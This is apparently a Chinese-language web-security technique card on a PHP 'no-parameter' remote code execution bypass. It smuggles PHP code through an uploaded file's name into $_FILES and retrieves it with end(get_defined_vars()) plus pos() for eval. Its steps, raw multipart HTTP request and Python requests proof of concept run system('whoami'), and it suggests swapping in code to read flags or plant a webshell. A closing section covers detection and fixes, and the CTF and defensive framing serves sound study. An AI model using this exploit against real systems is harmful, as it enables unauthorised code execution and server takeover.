---
id: web-php-rce-no-param-get-defined-vars-files-channel
title: 无参数 RCE 的 $_FILES 通道：GET/POST/COOKIE 不可用时用 get_defined_vars 的 end+pos 取上传文件名当代码执行
type: scenario
domain: web
path: web/php/rce
technique: php-no-param-get-defined-vars-files
aliases:
- $_FILES 无参数 RCE
- end(get_defined_vars()) 上传文件名
- pos(pos(end(get_defined_vars())))
- 无参数命令执行 $_FILES
- 上传文件名当代码
tags:
- php
- rce
- no-parameter
- get-defined-vars
- files
- file-upload
- eval
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V852
  verified_at: '2026-11-16T08:09:00+08:00'
  notes: 已对照原文核对：$FILES 通道的 end+pos(pos) 取文件名链与原文 Python 片段一致；原文无成功回显截图，confidence=medium 合理
---

## 一句话结论

在无参数 RCE 中，当 `$_GET`/`$_POST`/`$_COOKIE` 的参数值被应用过滤、无法承载代码时，可以改走 `$_FILES`：`get_defined_vars()` 返回的数组中最后一项是 `$_FILES`，`end()` 定位到它、再用两次 `pos()` 取出上传文件名，`eval` 会把文件名当作 PHP 代码执行——上传文件名是 multipart 表单的一部分，通常不在常规参数过滤范围内。

## 原理

- 无参数校验式（`';' === preg_replace('/[^\W]+\((?R)?\)/', '', $input)`）只放行裸函数调用链，`get_defined_vars()`、`end(...)`、`pos(...)`、`eval(...)` 都能通过。
- `get_defined_vars()` 无参，返回当前作用域全部已定义变量；其中包含超全局数组，原文观察返回顺序为 `$_GET -> $_POST -> $_COOKIE -> $_FILES`，`end(get_defined_vars())` 取最后一个元素即 `$_FILES` 数组。
- `$_FILES` 每个上传字段的值是包含 `name`/`type`/`tmp_name`/`error`/`size` 的关联数组，第一个元素 `name` 就是客户端提交的原始文件名。第一次 `pos()` 进入该字段数组，第二次 `pos()` 取到文件名。
- 文件名来自 multipart 请求的 `Content-Disposition: ...; filename="..."`，客户端完全可控，且不经过应用对 GET/POST/Cookie 参数值的过滤。`eval` 执行文件名内容即任意 PHP 代码执行。
- 为什么成立：过滤器的覆盖面是“常规输入参数”，而 `get_defined_vars()` 把 `$_FILES` 整棵数组作为数据带进被求值代码，属于数据通道替换绕过。
- 原文的 Python 片段把代码写在 `files` 字典的字段名上（`{"system('whoami');": ""}`），取值命中的是 `$_FILES` 内层数组的第一个元素（`name`）；正式利用时应以「上传文件名 = PHP 代码」为准，字段名/文件名与数组元素的对应关系建议在目标上先探测确认。

## 触发条件

- 存在 `eval($_GET[...])` / `eval($_POST[...])` 等动态求值入口，前置校验只允许无参函数调用。
- `get_defined_vars`、`eval`（或 `assert`）未被 `disable_functions` 禁用，`system` 等命令函数可用或可用其它方式外带。
- 目标存在可用的文件上传点（任意表单/multipart 接口即可），PHP 未对文件名做严格白名单（文件名本身不落盘也可以，只要能进入 `$_FILES`）。
- `$_GET`/`$_POST`/`$_COOKIE` 的值被过滤或不可用，常规变量通道失效。

## 利用步骤

1. 先确认无参校验与 `get_defined_vars` 可用：提交 `var_dump(get_defined_vars());`（嵌套裸调用可过正则）观察是否回显。
2. 构造 multipart 请求，查询参数 `code=eval(pos(pos(end(get_defined_vars()))));`，上传一个文件，文件名设为 `system('whoami');`。
3. 观察响应中的命令输出；若取到的不是文件名，改用 `pos(pos(reset(...)))`、`next()` 等调整数组位置或字段顺序重试。
4. 成功后将文件名换成读 flag 或写 WebShell 的 PHP 代码。

## PoC

最小 multipart 请求形态：

```http
POST /1.php?code=eval(pos(pos(end(get_defined_vars())))); HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="f"; filename="system('whoami');"
Content-Type: application/octet-stream

x
------x--
```

原文 Python 形式（字段名携带代码，未给出响应截图）：

```python
import requests

files = {"system('whoami');": ""}
r = requests.post(
    "http://target/1.php?code=eval(pos(pos(end(get_defined_vars()))));",
    files=files,
)
print(r.content.decode("utf-8", "ignore"))
```

## 变体与关联

- [[web-php-rce-no-param-get-defined-vars]]：同一条 `get_defined_vars` 核心链，但那张卡走 GET 参数通道；本卡是在参数过滤场景下把数据入口换到 `$_FILES`，触发条件与 PoC 不同。
- [[web-php-rce-no-param-header-channel-end-array-shift]]：请求头通道，同样是无参 RCE 的外部数据入口替换。
- [[web-php-rce-session-id-content-command]]：Cookie 会话 ID 通道。
- 变体：`end()` 可换 `array_shift`/`array_reverse`+`current` 调整取值位置；文件名中的代码可换成任意 PHP，包括写文件、回连；若 `pos` 被过滤，用 `reset`/`current`/`array_shift` 替代。
- 边界：PHP 8.1+ 对 `$_FILES` 字段名的解析更严格，但仍保留 `name` 元素；multipart 解析失败、`file_uploads=Off` 时通道不可用；原文未提供该变体的成功回显截图，置信度定为 medium。

## 检测与防御

- 检测：eval 参数中出现 `get_defined_vars` 与 `pos`/`end` 组合；上传请求的文件名包含 PHP 代码特征（`system(`、`eval(`、`<?php`、分号引号组合）；同一请求同时出现无参函数链与 multipart 上传。
- 修复：禁止对用户输入 `eval`；若必须动态求值，用固定业务函数白名单并重新构造调用，而不是执行原串。
- 加固：`disable_functions` 覆盖 `get_defined_vars`、`system` 等；上传文件名强制重命名为随机串、过滤危险字符；WAF 检查 multipart 文件名。
